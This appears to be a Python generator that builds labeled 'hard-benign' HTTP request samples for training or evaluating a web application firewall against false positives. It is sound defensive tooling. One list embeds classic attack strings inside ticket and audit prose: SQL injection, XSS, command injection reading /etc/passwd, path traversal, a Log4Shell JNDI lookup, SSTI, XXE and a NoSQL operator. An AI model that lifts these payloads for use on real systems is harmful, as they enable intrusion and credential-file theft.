"""First-party generator for realistic developer & B2B hard-benign requests (`wafi_hard_benign`).

Covers all 3 hard-benign diagnostic subtypes (`prose`, `api`, `cookies`) across
diverse HTTP methods and surfaces (`GET/query`, `POST/form`, `POST/json`, `header`, `cookie`)
to suppress production false positives on developer portals, CMS editors, and modern APIs.
"""

from __future__ import annotations

import base64
import json
import urllib.parse
from typing import Any, Dict, List

from wafi_datasets.generators import register_generator
from wafi_datasets.generators.base import SuiteGenerator


HOSTS = (
    "docs.devportal.example",
    "community.cloudsuite.example",
    "api.workhub.example",
    "console.analytics.example",
    "cms.publish.example",
    "support.deskflow.example",
    "wiki.engops.example",
    "studio.notebook.example",
)
UAS = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
)

PROSE_SAMPLES = [
    ("sql_doc", "How to select active users from orders table and order by created_at desc in PostgreSQL?"),
    ("sql_union_doc", "Difference between UNION and UNION ALL when joining two reporting views"),
    ("sql_backtick_runbook", "Run `SELECT count(*) FROM invoices GROUP BY region` before cutover and verify totals."),
    ("sql_analytics_note", "BI handbook: write `SELECT date_trunc('day', ts), sum(amount) FROM ledger WHERE status = 'paid' GROUP BY 1`."),
    ("apostrophe_name", "Shipping address for Patrick O'Brien and Maria D'Angelo — please select gift wrap"),
    ("apostrophe_filter", "Search books by 'Orwell' or 'Huxley' where rating > 4"),
    ("html_tutorial", "In React JSX, avoid raw <div> or <span class='badge'> inside markdown headings"),
    ("html_rich_preview", "<p>Release <strong>v2.4</strong> improves <code>cache</code> hit rate and reduces tail latency.</p>"),
    ("html_comment", "Use <!-- TODO: update footer --> for temporary template notes"),
    ("template_doc", "Jinja greeting template: Hello {{customer_name}}, order #{{order_id}} ships tomorrow."),
    ("template_short_var", "Welcome {{first_name}} — your workspace {{org_slug}} is ready."),
    ("shell_doc", "Troubleshooting Linux: check PATH with echo $HOME && ls -la in your local terminal"),
    ("path_doc", "Import relative stylesheet using ../styles/theme.css or ../../shared/tokens.css"),
    ("cjk_mixed", "用户 O'Connor 询问：如何在 Markdown 里写 `select * from demo` 代码块而不报错？"),
    ("regex_doc", "Email validation pattern: ^[a-z0-9._%+-]+@[a-z0-9.-]+\\.[a-z]{2,}$ with anchors"),
    ("xpath_doc", "XML guide: find title nodes with /catalog/book/title in XSLT stylesheets"),
    ("ldap_doc", "Active Directory filter reference: (objectClass=person) for staff directory sync"),
    ("nosql_doc", "MongoDB aggregation docs explain how $match and $group pipeline stages work"),
    ("el_doc", "Spring Boot application.yml uses ${SERVER_PORT:8080} for environment defaults"),
    ("js_note", "Remember to escape quotes like 'hello' and \"world\" before rendering CSV exports"),
    ("py_snippet", "Python review note: if user.role == 'editor' and len(items) > 0: print('ok')"),
    ("ts_snippet", "TypeScript check: const ok = items.filter((x) => x.status !== 'draft' && x.count >= 1);"),
    ("local_ws_note", "Desktop companion app connects to local bridge wss://127.0.0.1:5900/ or ws://localhost:3000/hmr during dev."),
    # Quoted-attack discussion prose (support tickets, WAF audit notes, developer docs):
    # "Store/discuss it, don't execute it" — inspired by Harness JEV security control findings.
    ("quoted_sqli_ticket", "Support ticket #4812: customer reported our WAF alert after pasting ' OR 1=1-- into the tutorial quiz; please review rule log."),
    ("quoted_xss_ticket", "Bug report from QA: the sanitizer correctly escaped <script>alert(1)</script> inside the preview card and rendered plain text."),
    ("quoted_shell_doc", "Incident postmortem note: legacy scanner probed '; cat /etc/passwd' against /healthz and received HTTP 403 as expected."),
    ("quoted_path_doc", "Security checklist: verify static file handler rejects traversal examples such as ../../etc/passwd before release."),
    ("quoted_jndi_note", "SOC weekly summary: automated crawlers sent ${jndi:ldap://scanner.example/test} probes in User-Agent; all blocked at edge."),
    ("quoted_ssti_guide", "Template hardening guide: never pass user strings directly into Jinja so inputs like {{7*7}} remain literal text."),
    ("quoted_xxe_audit", "XML parser hardening checklist: confirm external entities like <!ENTITY xxe SYSTEM 'file:///etc/passwd'> are disabled."),
    ("quoted_nosql_review", "Code review comment: validate query schema so client JSON cannot supply operator keys like {\"$ne\": null}."),
]

# Symmetrically encoded benign strings (URL / Base64 / Hex / JSON Unicode) so ML models never treat encoding itself as an attack shortcut.
ENCODED_BENIGN_PLAIN = (
    ("url_en_phrase", "Quarterly revenue report for APAC region (Q4 2026) — approved by finance"),
    ("url_json_filter", '{"status":"shipped","warehouse":"singapore","priority":"standard"}'),
    ("b64_release_note", "Release v2.8 changelog: improved cache warming, retry backoff, and CSV export speed."),
    ("b64_user_prefs", '{"theme":"light","locale":"en-US","timezone":"Asia/Singapore","digest":"weekly"}'),
    ("hex_invoice_ref", "invoice-2026-12-apac-customer-88412-approved"),
    ("hex_catalog_path", "/docs/guides/getting-started/quick-reference.html"),
    ("uesc_greeting", "Welcome \\u007b\\u007bcustomer_name\\u007d\\u007d to Q4 partner portal"),
)

API_JSON_SAMPLES = [
    ("oauth_cb", {"redirect_uri": "https://app.workhub.example/oauth/callback?state=abc123&next=/dashboard", "scope": "read:profile"}),
    ("benign_flags", {"username": "j.smith", "isAdmin": False, "role": "viewer", "debug": False}),
    ("markdown_comment", {"title": "Migration Notes", "body": "Run `SELECT count(*) FROM invoices GROUP BY region` before cutover."}),
    ("template_preview", {"subject": "Welcome {{first_name}}", "footer": "Unsubscribe at https://mail.example/optout"}),
    ("graphql_read", {"query": "query GetOrders($limit: Int!) { orders(limit: $limit) { id total status __typename } }", "variables": {"limit": 20}}),
    ("webhook_cfg", {"target_url": "https://hooks.partner.example/v2/events", "events": ["order.paid", "order.shipped"]}),
    ("rich_html", {"article_id": 482, "summary": "<p>Release <strong>v2.4</strong> improves <code>cache</code> hit rate.</p>"}),
    ("code_snippet", {"lang": "python", "snippet": "if user.role == 'editor' and len(items) > 0: print('ok')"}),
    ("nested_filter", {"filters": [{"field": "status", "op": "in", "values": ["open", "pending"]}], "sort": "updated_at"}),
    ("b64_meta", {"attachment": "report.pdf", "checksum_b64": base64.b64encode(b"report-metadata:v1;owner='ops'").decode("ascii")}),
    ("local_bridge", {"bridge_url": "wss://127.0.0.1:5900/", "client": "desktop-agent", "protocol": "v2"}),
    ("sql_runbook", {"doc_id": "ops-19", "notes": "Verify `SELECT region, count(*) FROM orders GROUP BY region` matches warehouse export."}),
]

COOKIE_SAMPLES = [
    ("ga_prefs", "prefs=lang=en&theme='dark'&tz=UTC+8; _ga=GA1.2.123456789.1735689600"),
    ("oauth_state", "redirect_after_login=https://docs.devportal.example/guides/v2?tab=sql; csrf=tok998877"),
    ("jwt_session", "session=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyXzQyIiwibmFtZSI6Ik8nQnJpZW4ifQ.sig_demo_123"),
    ("filter_cookie", "last_query=select+release+notes+from+2025; view=compact"),
]

_TOPIC_CONTEXTS = (
    "billing", "analytics", "fulfillment", "onboarding", "catalog", "warehouse",
    "search", "notifications", "observability", "audit", "identity", "integrations",
    "reporting", "localization", "scheduling", "publishing", "messaging", "archive",
    "support", "compliance", "metrics", "payments", "inventory", "crm",
    "workflow", "devops", "security-docs", "sdk", "portal", "mobile-sync",
)


@register_generator("wafi_hard_benign")
class WafiHardBenignGenerator(SuiteGenerator):
    description = "First-party developer, CMS, modern API, encoded, and quoted-attack hard-benign corpus."

    def generate_records(self) -> List[Dict[str, Any]]:
        out: List[Dict[str, Any]] = []
        idx = 0

        # 30 diverse topic contexts (~3,200+ requests; last 2 batches routed to year=2026 for eval_temporal FPR)
        for topic_idx, topic_name in enumerate(_TOPIC_CONTEXTS):
            host = HOSTS[topic_idx % len(HOSTS)]
            ua = UAS[topic_idx % len(UAS)]
            yr = 2026 if topic_idx >= (len(_TOPIC_CONTEXTS) - 2) else 2024

            for slug, text in PROSE_SAMPLES:
                variant = f"[{topic_name}] {text} (rev {topic_idx + 1})"
                # 1. GET query
                idx += 1
                q = urllib.parse.quote_plus(variant)
                out.append(
                    {
                        "case_id": f"prose_q_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"prose:{slug}",
                        "group_id": f"hb_topic:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "GET",
                        "uri": f"/search?q={q}&page={topic_idx + 1}",
                        "headers": [["Host", host], ["User-Agent", ua]],
                        "body": "",
                    }
                )
                # 2. POST form
                idx += 1
                body_form = f"comment={q}&section={topic_name}-{topic_idx}"
                out.append(
                    {
                        "case_id": f"prose_f_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"prose:{slug}",
                        "group_id": f"hb_topic:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "POST",
                        "uri": "/forum/preview",
                        "headers": [
                            ["Host", host],
                            ["User-Agent", ua],
                            ["Content-Type", "application/x-www-form-urlencoded"],
                        ],
                        "body": body_form,
                    }
                )

            for slug, payload_obj in API_JSON_SAMPLES:
                obj = dict(payload_obj)
                obj["batch"] = topic_idx + 1
                obj["module"] = topic_name
                if slug == "local_bridge":
                    obj["bridge_url"] = f"wss://127.0.0.1:{5900 + topic_idx}/"
                idx += 1
                out.append(
                    {
                        "case_id": f"api_j_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"api:{slug}",
                        "group_id": f"hb_api:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "POST",
                        "uri": f"/api/v1/{slug.replace('_', '-')}",
                        "headers": [
                            ["Host", host],
                            ["User-Agent", ua],
                            ["Content-Type", "application/json"],
                        ],
                        "body": json.dumps(obj, ensure_ascii=False),
                    }
                )

            # Benign exploded array HPP & OAuth callback query
            idx += 1
            out.append(
                {
                    "case_id": f"api_hpp_{topic_idx}_{idx}",
                    "track": "lakehouse",
                    "label": "benign",
                    "bucket": "benign",
                    "attack_class": "benign",
                    "orig_class": "api:exploded_array",
                    "group_id": f"hb_api:{topic_idx}:exploded_array",
                    "year": yr,
                    "method": "GET",
                    "uri": f"/api/v1/items?tag={topic_name}&tag=beta&redirect_uri={urllib.parse.quote('https://app.workhub.example/home?p=' + str(topic_idx), safe='')}",
                    "headers": [["Host", host], ["User-Agent", ua]],
                    "body": "",
                }
            )

            for slug, cookie_val in COOKIE_SAMPLES:
                idx += 1
                out.append(
                    {
                        "case_id": f"ck_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"cookies:{slug}",
                        "group_id": f"hb_ck:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "GET",
                        "uri": f"/account/settings?tab={topic_idx}",
                        "headers": [
                            ["Host", host],
                            ["User-Agent", ua],
                            ["Cookie", f"{cookie_val}; trace={topic_name}-{topic_idx}"],
                        ],
                        "body": "",
                    }
                )

            # Symmetrically encoded benign payloads (URL-encoded, Base64, Hex, JSON Unicode) across query & JSON body
            for slug, plain in ENCODED_BENIGN_PLAIN:
                variant = f"{plain} [{topic_name} #{topic_idx + 1}]"
                if slug.startswith("url_"):
                    enc_val = urllib.parse.quote(variant, safe="")
                elif slug.startswith("b64_"):
                    enc_val = base64.b64encode(variant.encode("utf-8")).decode("ascii")
                elif slug.startswith("hex_"):
                    enc_val = variant.encode("utf-8").hex()
                else:
                    enc_val = variant
                idx += 1
                out.append(
                    {
                        "case_id": f"enc_q_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"api:encoded_{slug}",
                        "group_id": f"hb_enc:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "GET",
                        "uri": f"/api/v1/decode-preview?token={urllib.parse.quote(enc_val, safe='')}&v={topic_idx + 1}",
                        "headers": [["Host", host], ["User-Agent", ua]],
                        "body": "",
                    }
                )
                idx += 1
                out.append(
                    {
                        "case_id": f"enc_j_{topic_idx}_{slug}_{idx}",
                        "track": "lakehouse",
                        "label": "benign",
                        "bucket": "benign",
                        "attack_class": "benign",
                        "orig_class": f"api:encoded_{slug}",
                        "group_id": f"hb_enc:{topic_idx}:{slug}",
                        "year": yr,
                        "method": "POST",
                        "uri": "/api/v1/notes/import",
                        "headers": [
                            ["Host", host],
                            ["User-Agent", ua],
                            ["Content-Type", "application/json"],
                        ],
                        "body": json.dumps({"encoding": slug.split("_", 1)[0], "data": enc_val, "module": topic_name, "batch": topic_idx + 1}),
                    }
                )

        return out
